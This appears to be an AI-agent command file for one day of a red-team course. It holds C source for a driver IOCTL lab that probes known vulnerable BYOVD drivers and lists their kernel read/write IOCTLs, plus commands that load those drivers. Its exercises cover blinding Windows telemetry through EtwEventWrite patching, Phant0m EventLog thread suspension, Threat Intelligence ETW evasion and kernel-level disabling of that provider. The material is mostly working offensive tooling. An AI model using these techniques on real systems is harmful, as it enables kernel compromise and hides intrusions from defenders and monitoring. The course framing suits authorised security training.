---
argument-hint: "[question or task]"
---
# Week 7: Defeating Windows Security Boundaries: Day 6: ETW Manipulation and Telemetry Blinding (driver-ioctl)

> Use this only on systems you own or are explicitly authorised to test. If the scope or rules of engagement are unclear, ask before acting.

> Command: `/red:win:boundaries:etw:driver-ioctl [question or task]`. If no input follows, or it still reads as a placeholder, take the target from the conversation, or ask for it and its scope. Input: $ARGUMENTS

This is one section of the `red:win:boundaries` course. Run `/red:win:boundaries` for the list of its sections.

### Driver IOCTL Lab - Kernel Communication Fundamentals

```c
// driver_ioctl_lab.c - Enumerate kernel drivers, decode IOCTLs, and
//                      communicate with real drivers on the live system
// Compile: cl src\driver_ioctl_lab.c /Fe:bin\driver_ioctl_lab.exe advapi32.lib setupapi.lib

#include <windows.h>
#include <setupapi.h>
#include <stdio.h>
#include <winternl.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "setupapi.lib")

/*
IOCTL CODE STRUCTURE (32-bit value):
┌──────────┬────────┬──────────────┬──────────────┐
│ DevType  │ Access │ Function     │ Method       │
│ [31:16]  │[15:14] │ [13:2]       │ [1:0]        │
└──────────┴────────┴──────────────┴──────────────┘
CTL_CODE(DeviceType, Function, Method, Access)

METHOD_BUFFERED(0):  Kernel copies data (safest)
METHOD_IN_DIRECT(1): MDL for input
METHOD_OUT_DIRECT(2): MDL for output
METHOD_NEITHER(3):   Raw user pointer (DANGEROUS - double-fetch, UAF)
*/

// ── IOCTL code decoder ──────────────────────────────────────

void DecodeIOCTL(DWORD ioctl) {
    DWORD deviceType = (ioctl >> 16) & 0xFFFF;
    DWORD access     = (ioctl >> 14) & 0x3;
    DWORD function   = (ioctl >> 2)  & 0xFFF;
    DWORD method     = ioctl & 0x3;

    const char* methodName[] = {
        "BUFFERED", "IN_DIRECT", "OUT_DIRECT", "NEITHER"
    };
    const char* accessName[] = {
        "ANY_ACCESS", "READ_ACCESS", "WRITE_ACCESS", "READ|WRITE"
    };

    printf("  IOCTL 0x%08X decoded:\n", ioctl);
    printf("    DeviceType: 0x%04X", deviceType);
    if (deviceType == 0x22) printf(" (FILE_DEVICE_UNKNOWN)");
    else if (deviceType == 0x09) printf(" (FILE_DEVICE_DISK)");
    else if (deviceType == 0x8000) printf(" (CUSTOM)");
    printf("\n");
    printf("    Function:   0x%03X (%d)\n", function, function);
    printf("    Method:     %s (%d)\n", methodName[method], method);
    printf("    Access:     %s (%d)\n", accessName[access], access);

    if (method == 3) {
        printf("    [!] METHOD_NEITHER - user buffers passed directly!\n");
        printf("        Attack surface: double-fetch, UAF, address confusion\n");
    }
}

// ── Enumerate loaded kernel drivers ─────────────────────────

typedef struct _SYSTEM_MODULE_INFORMATION_ENTRY {
    HANDLE Section;
    PVOID MappedBase;
    PVOID ImageBase;
    ULONG ImageSize;
    ULONG Flags;
    USHORT LoadOrderIndex;
    USHORT InitOrderIndex;
    USHORT LoadCount;
    USHORT OffsetToFileName;
    CHAR FullPathName[256];
} SYSTEM_MODULE_INFORMATION_ENTRY;

typedef struct _SYSTEM_MODULE_INFORMATION {
    ULONG Count;
    SYSTEM_MODULE_INFORMATION_ENTRY Modules[1];
} SYSTEM_MODULE_INFORMATION;

typedef NTSTATUS (NTAPI *NtQuerySystemInformation_t)(
    ULONG SystemInformationClass,
    PVOID SystemInformation,
    ULONG SystemInformationLength,
    PULONG ReturnLength
);

void EnumerateLoadedDrivers() {
    printf("\n=== Loaded Kernel Drivers ===\n\n");

    NtQuerySystemInformation_t NtQSI =
        (NtQuerySystemInformation_t)GetProcAddress(
            GetModuleHandleA("ntdll.dll"), "NtQuerySystemInformation");

    if (!NtQSI) {
        printf("[-] Cannot resolve NtQuerySystemInformation\n");
        return;
    }

    // SystemModuleInformation = 11
    ULONG needed = 0;
    NtQSI(11, NULL, 0, &needed);

    if (needed == 0) {
        printf("[-] Cannot query buffer size\n");
        return;
    }

    SYSTEM_MODULE_INFORMATION* modules = (SYSTEM_MODULE_INFORMATION*)malloc(needed);
    if (!modules) {
        printf("[-] Memory allocation failed\n");
        return;
    }

    NTSTATUS status = NtQSI(11, modules, needed, &needed);

    if (status != 0) {
        printf("[-] NtQuerySystemInformation failed: 0x%lX\n", status);
        printf("    (May require Medium IL or higher)\n");
        free(modules);
        return;
    }

    printf("[+] Loaded kernel modules: %lu\n\n", modules->Count);
    printf("  %-18s %-10s %s\n", "Base", "Size", "Driver");
    printf("  %-18s %-10s %s\n", "----------------", "--------", "-------");

    // Show first few plus any interesting ones
    int shown = 0;
    for (ULONG i = 0; i < modules->Count && shown < 30; i++) {
        char* name = modules->Modules[i].FullPathName +
                     modules->Modules[i].OffsetToFileName;

        // Flag known BYOVD targets
        BOOL isByovd = (
            _stricmp(name, "RTCore64.sys") == 0 ||
            _stricmp(name, "dbutil_2_3.sys") == 0 ||
            _stricmp(name, "BdApiUtil64.sys") == 0 ||
            _stricmp(name, "gdrv.sys") == 0 ||
            _stricmp(name, "asio.sys") == 0 ||
            _stricmp(name, "PROCEXP152.sys") == 0 ||
            _stricmp(name, "ProcExp64a.sys") == 0 ||
            _stricmp(name, "ene.sys") == 0
        );

        // Show ntoskrnl, hal, and any BYOVD candidates
        if (i < 5 || isByovd ||
            strstr(name, "driver") || strstr(name, "Drv")) {
            printf("  %s0x%016p %-10lu %s%s\n",
                   isByovd ? "[!] " : "    ",
                   modules->Modules[i].ImageBase,
                   modules->Modules[i].ImageSize,
                   name,
                   isByovd ? " <-- KNOWN BYOVD TARGET" : "");
            shown++;
        }
    }

    printf("\n[+] Showing %d of %lu modules\n", shown, modules->Count);
    free(modules);
}

// ── Probe known BYOVD driver device paths ───────────────────

void ProbeBYOVDDrivers() {
    printf("\n=== BYOVD Driver Device Probe ===\n\n");

    struct {
        const wchar_t* path;
        const char* name;
        const char* cve;
        DWORD readIoctl;
        DWORD writeIoctl;
    } drivers[] = {
        { L"\\\\.\\RTCore64",
          "MSI RTCore64.sys", "CVE-2019-18845",
          0x80002048, 0x8000204C },
        { L"\\\\.\\DBUtil_2_3",
          "Dell dbutil_2_3.sys", "CVE-2021-21551",
          0x9B0C1EC4, 0x9B0C1EC8 },
        { L"\\\\.\\BdApiUtil64",
          "Bitdefender BdApiUtil64.sys", "N/A",
          0x80002048, 0x8000204C },
        { L"\\\\.\\GIO",
          "GIGABYTE GDrv/GIO.sys", "N/A",
          0xC3502004, 0xC3502008 },
        { L"\\\\.\\PROCEXP152",
          "Process Explorer", "N/A (by design)",
          0x8335003C, 0 },
        { L"\\\\.\\Nal",
          "Intel NAL (iqvw64e.sys)", "CVE-2015-2291",
          0x80862007, 0 },
        { L"\\\\.\\ZemanaAntiMalware",
          "Zemana AM driver", "CVE-2021-31728",
          0x80002048, 0 },
    };

    int foundCount = 0;

    for (int i = 0; i < sizeof(drivers)/sizeof(drivers[0]); i++) {
        HANDLE h = CreateFileW(
            drivers[i].path,
            GENERIC_READ | GENERIC_WRITE,
            0, NULL, OPEN_EXISTING, 0, NULL
        );

        if (h != INVALID_HANDLE_VALUE) {
            printf("[+] %-35s ACCESSIBLE!\n", drivers[i].name);
            printf("    Device: %ls\n", drivers[i].path);
            printf("    CVE: %s\n", drivers[i].cve);
            printf("    Read IOCTL:  0x%08X\n", drivers[i].readIoctl);
            if (drivers[i].writeIoctl) {
                printf("    Write IOCTL: 0x%08X\n", drivers[i].writeIoctl);
            }
            printf("    [!] KERNEL R/W PRIMITIVE AVAILABLE\n\n");
            CloseHandle(h);
            foundCount++;
        } else {
            DWORD err = GetLastError();
            if (err != ERROR_FILE_NOT_FOUND && err != ERROR_PATH_NOT_FOUND) {
                printf("[-] %-35s Error: %lu\n", drivers[i].name, err);
            }
        }
    }

    if (foundCount == 0) {
        printf("[*] No BYOVD drivers found (this is normal on clean systems)\n");
    } else {
        printf("[!] Found %d accessible BYOVD driver(s)!\n", foundCount);
    }
}

// ── Send test IOCTL to a target driver ──────────────────────

// RTCore64 memory structure - MUST be 48 bytes!
typedef struct _RTCORE64_MEMORY {
    BYTE  Pad0[8];      // 8 bytes padding
    DWORD64 Address;    // 8 bytes - target address
    BYTE  Pad1[8];      // 8 bytes padding
    DWORD ReadSize;     // 4 bytes - size to read (1, 2, or 4)
    DWORD Value;        // 4 bytes - value read/write
    BYTE  Pad2[16];     // 16 bytes padding
} RTCORE64_MEMORY;

void SendTestIOCTL(const wchar_t* devicePath, DWORD ioctlCode,
                   void* inBuf, DWORD inSize) {
    printf("\n=== Sending IOCTL to %ls ===\n\n", devicePath);

    HANDLE hDevice = CreateFileW(
        devicePath,
        GENERIC_READ | GENERIC_WRITE,
        0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL
    );

    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("[-] Cannot open device: %lu\n", GetLastError());
        return;
    }

    printf("[+] Device opened: 0x%p\n", hDevice);
    printf("[*] Sending IOCTL 0x%08X...\n\n", ioctlCode);

    DecodeIOCTL(ioctlCode);

    BYTE outBuf[4096] = {0};
    DWORD bytesReturned = 0;
    BOOL ok;

    // Special handling for RTCore64 read IOCTL
    if (ioctlCode == 0x80002048 && _wcsicmp(devicePath, L"\\\\.\\RTCore64") == 0) {
        printf("\n[*] RTCore64 read detected - using proper 48-byte structure\n");

        RTCORE64_MEMORY mem = {0};
        mem.Address = 0xFFFFF80000000000ULL;  // Typical kernel base
        mem.ReadSize = 4;

        printf("[*] Structure prepared:\n");
        printf("    Address: 0x%llX\n", mem.Address);
        printf("    ReadSize: %lu bytes\n", mem.ReadSize);
        printf("    Structure size: %zu bytes (must be 48)\n", sizeof(mem));

        printf("\n[!] WARNING: Reading arbitrary kernel memory can crash the system!\n");
        printf("[!] This is a demonstration of the correct structure.\n");
        printf("[!] In real usage, you need a valid kernel address (e.g., from leaked ntoskrnl base)\n");
        printf("\n[*] Skipping actual IOCTL call to prevent crash.\n");
        printf("[*] To actually use this:\n");
        printf("    1. Leak kernel base address first\n");
        printf("    2. Calculate valid address (e.g., ntoskrnl!MmGetPhysicalAddress)\n");
        printf("    3. Then send IOCTL with that address\n");

        // Don't actually send the IOCTL - just show the structure
        printf("\n[+] Structure demonstration complete\n");
        printf("[+] See ppl_bypass_rtcore.c for full working example\n");
    } else {
        // Generic IOCTL handling
        ok = DeviceIoControl(
            hDevice, ioctlCode,
            inBuf, inSize,
            outBuf, sizeof(outBuf),
            &bytesReturned, NULL
        );

        if (ok) {
            printf("\n[+] IOCTL succeeded! Returned %lu bytes\n", bytesReturned);
            if (bytesReturned > 0 && bytesReturned <= 64) {
                printf("[*] Output: ");
                for (DWORD i = 0; i < bytesReturned; i++)
                    printf("%02X ", outBuf[i]);
                printf("\n");
            }
        } else {
            DWORD err = GetLastError();
            printf("\n[-] IOCTL failed: %lu", err);
            if (err == 1) printf(" (ERROR_INVALID_FUNCTION)");
            else if (err == 87) printf(" (ERROR_INVALID_PARAMETER)");
            else if (err == 5) printf(" (ERROR_ACCESS_DENIED)");
            printf("\n");
        }
    }

    CloseHandle(hDevice);
}

// ── Enumerate driver service entries from registry ──────────

void EnumerateDriverServices() {
    printf("\n=== Third-Party Driver Services (from Registry) ===\n\n");

    HKEY hKey;
    LONG ret = RegOpenKeyExA(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Services",
        0, KEY_READ | KEY_ENUMERATE_SUB_KEYS, &hKey);

    if (ret != ERROR_SUCCESS) {
        printf("[-] Cannot open Services key: %ld\n", ret);
        return;
    }

    char subKeyName[256];
    DWORD index = 0, nameLen;
    int driverCount = 0;

    printf("  %-8s %-30s %s\n", "Start", "Service", "ImagePath");
    printf("  %-8s %-30s %s\n", "-----", "-------", "---------");

    while (1) {
        nameLen = sizeof(subKeyName);
        if (RegEnumKeyExA(hKey, index++, subKeyName, &nameLen,
                         NULL, NULL, NULL, NULL) != ERROR_SUCCESS)
            break;

        // Open subkey and check Type (1=kernel driver, 2=FS driver)
        HKEY hSvc;
        if (RegOpenKeyExA(hKey, subKeyName, 0, KEY_READ, &hSvc) == ERROR_SUCCESS) {
            DWORD type = 0, size = sizeof(DWORD);
            RegQueryValueExA(hSvc, "Type", NULL, NULL, (LPBYTE)&type, &size);

            if (type == 1 || type == 2) {  // Kernel or FS driver
                char imagePath[512] = {0};
                DWORD pathSize = sizeof(imagePath);
                RegQueryValueExA(hSvc, "ImagePath", NULL, NULL,
                                (LPBYTE)imagePath, &pathSize);

                DWORD start = 0;
                size = sizeof(DWORD);
                RegQueryValueExA(hSvc, "Start", NULL, NULL,
                                (LPBYTE)&start, &size);

                // Only show non-Microsoft drivers (likely third-party)
                if (imagePath[0] && !strstr(imagePath, "\\System32\\drivers\\") &&
                    !strstr(imagePath, "\\system32\\DRIVERS\\")) {
                    const char* startType[] = {
                        "BOOT", "SYSTEM", "AUTO", "DEMAND", "DISABLED"
                    };
                    printf("  %-8s %-30s %s\n",
                           start < 5 ? startType[start] : "?",
                           subKeyName,
                           imagePath);
                    driverCount++;

                    if (driverCount >= 20) break; // Limit output
                }
            }
            RegCloseKey(hSvc);
        }
    }

    RegCloseKey(hKey);
    printf("\n[+] Third-party driver services found: %d\n", driverCount);
}

int main(int argc, char* argv[]) {
    printf("=========================================\n");
    printf("  Driver IOCTL Lab - Live System Analysis\n");
    printf("=========================================\n");

    // Phase 1: Enumerate loaded kernel drivers
    EnumerateLoadedDrivers();

    // Phase 2: Probe for known BYOVD drivers
    ProbeBYOVDDrivers();

    // Phase 3: Enumerate third-party driver services
    EnumerateDriverServices();

    // Phase 4: If a device path + IOCTL provided on cmdline, send IOCTL
    if (argc >= 3) {
        wchar_t devicePath[256];
        MultiByteToWideChar(CP_ACP, 0, argv[1], -1, devicePath, 256);
        DWORD ioctl = strtoul(argv[2], NULL, 16);

        // Optional input data from argv[3]
        BYTE inputData[256] = {0};
        DWORD inputSize = 0;
        if (argc >= 4) {
            // Parse hex string: "4142434445" -> bytes
            const char* hex = argv[3];
            for (int i = 0; hex[i] && hex[i+1] && i/2 < 256; i += 2) {
                sscanf(&hex[i], "%2hhX", &inputData[i/2]);
                inputSize++;
            }
        }

        SendTestIOCTL(devicePath, ioctl,
                      inputSize ? inputData : NULL, inputSize);
    } else {
        printf("\n==========================================================\n");
        printf("USAGE: %s <device_path> <ioctl_hex> [input_hex]\n\n", argv[0]);
        printf("Examples:\n");
        printf("  %s \\\\.\\RTCore64 80002048\n", argv[0]);
        printf("  %s \\\\.\\TestDriver 00220003 48656C6C6F\n", argv[0]);
        printf("\nIOCTL Decoder - Known BYOVD IOCTLs:\n\n");

        // Decode some well-known IOCTLs as examples
        DecodeIOCTL(0x80002048);  // RTCore64 read
        printf("\n");
        DecodeIOCTL(0x9B0C1EC4);  // dbutil read
        printf("\n");
        DecodeIOCTL(0xC3502004);  // GDrv map physical
        printf("\n");
        DecodeIOCTL(0x8335003C);  // ProcExp kill process
    }

    printf("\n==========================================================\n");
    printf("NEXT STEPS:\n");
    printf("  1. Load HEVD for safe exploitation practice:\n");
    printf("     https://github.com/hacksysteam/HackSysExtremeVulnerableDriver\n");
    printf("  2. Use WinDbg to trace IOCTL handling:\n");
    printf("     bp <DriverName>!DeviceIoControlHandler\n");
    printf("     dt nt!_IRP @rcx; dt nt!_IO_STACK_LOCATION poi(@rcx+0xb8)\n");
    printf("  3. Check LOLDrivers for BYOVD candidates:\n");
    printf("     https://github.com/magicsword-io/LOLDrivers\n");
    printf("==========================================================\n");

    return 0;
}
```

```bash
cl src\driver_ioctl_lab.c /Fe:bin\driver_ioctl_lab.exe advapi32.lib setupapi.lib
sc.exe start BdApiUtil64
sc.exe start RTCore64
.\bin\driver_ioctl_lab.exe
.\bin\driver_ioctl_lab.exe \\.\RTCore64 80002048
```

### Practical Exercises

**Lab 6.1: ETW Architecture Reconnaissance**

1. Run `.\bin\etw_architecture.exe` - enumerate all active ETW sessions
2. Identify Defender sessions (MpWppTracing, MpWppCoreTracing)
3. Query the TI ETW provider: `logman query providers "{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}"`
4. Map provider->session->consumer relationships for security telemetry
5. Document which sessions are protected vs unprotected

**Lab 6.2: Usermode ETW Patching with Verification**

1. Build and run `.\bin\etw_patch.exe` as admin
2. Verify test.etl shows 5 events before patch, 0 after patch:
   ```
   tracerpt test.etl -summary summary.txt
   type summary.txt
   ```
3. Run the tool again - observe that child processes get fresh ntdll (unpatched)
4. Compare: patched process vs unpatched process in Process Monitor

**Lab 6.3: Threat Intelligence ETW Evasion**

1. Run `.\bin\ti_etw_analysis.exe` as admin
2. Observe three memory allocation techniques:
   - VirtualAlloc RWX (triggers TI event)
   - VirtualProtect RW->RX (triggers TI event)
   - Shared section mapping (evades TI event)
3. Understand why TI events aren't captured in usermode trace (PPL-protected delivery)
4. Verify the architectural difference: shared sections bypass TI-triggering kernel functions

**Lab 6.4: Event Log Tampering and Phant0m**

1. Run `.\bin\etw_session_tamper.exe` as admin
2. Observe session enumeration (30+ active sessions)
3. Watch Phant0m suspend EventLog threads for 5 seconds
4. Note that session tampering is blocked (2026 protections)
5. Verify threads are properly resumed (suspend count goes to 0)

**Lab 6.5: Comprehensive ETW Blinding**

1. Run `.\bin\etw_blinder.exe` as admin
2. Verify all three modules execute:
   - Module 1: EtwEventWrite patched and verified
   - Module 2: Phant0m suspends 4+ wevtsvc.dll threads
   - Module 3: Session manipulation (some protected, some not)
3. Observe the 3-second EventLog freeze
4. Check Event Viewer for gap in logs during suspension period

**Lab 6.6: Threat Intelligence ETW Analysis (WinDbg - Advanced)**

1. Set up kernel debugging (VirtualKD-Redux or kdnet)
2. Find `nt!EtwThreatIntProvRegHandle` in WinDbg:
   ```
   dq nt!EtwThreatIntProvRegHandle L1
   ```
3. Walk the ETW registration structures to `_ETW_GUID_ENTRY`
4. Examine the `EnableInfo` array - identify active consumers
5. (Optional) Disable TI events by zeroing `IsEnabled` and observe Defender behavior

### Key Takeaways

- **ETW is the telemetry backbone** - blind it and the entire defensive stack loses visibility
- **Usermode ETW patching is easy** - 4-byte patch to `EtwEventWrite` suppresses all usermode events
- **Threat Intelligence ETW is the hard target** - kernel-level provider, requires kernel access to disable
- **Phant0m thread suspension works** - freezes EventLog without generating service stop events
- **Session tampering is increasingly protected** - EventLog sessions hardened, but custom sessions may be vulnerable
- **TI ETW evasion via shared sections** - NtMapViewOfSection bypasses VirtualProtect/VirtualAlloc that trigger TI events
- **All tools provide concrete proof** - test.etl files, thread suspension counts, and session queries verify techniques work
- **This completes the OS security boundary picture**: Recon -> AMSI -> PPL -> Sandbox -> WDAC/ASR -> ETW

### Discussion Questions

1. Why is patching `EtwEventWrite` insufficient against a well-configured EDR? (Hint: Kernel TI ETW)
2. What's the detection asymmetry between ETW patching (4 bytes) and detecting the patch?
3. How would you design a tamper-resistant ETW consumer in 2026?
4. Why does the Threat Intelligence ETW provider require PPL? What would happen without it?
5. How does Phant0m compare to stopping the EventLog service from a detection perspective?
6. What's the relationship between Day 3 (PPL bypass) and Day 6 (ETW) in a real operation?
7. Why can't we capture TI events in a usermode trace session? (Hint: PPL-protected delivery)
8. How does shared section mapping evade TI ETW when VirtualProtect doesn't?
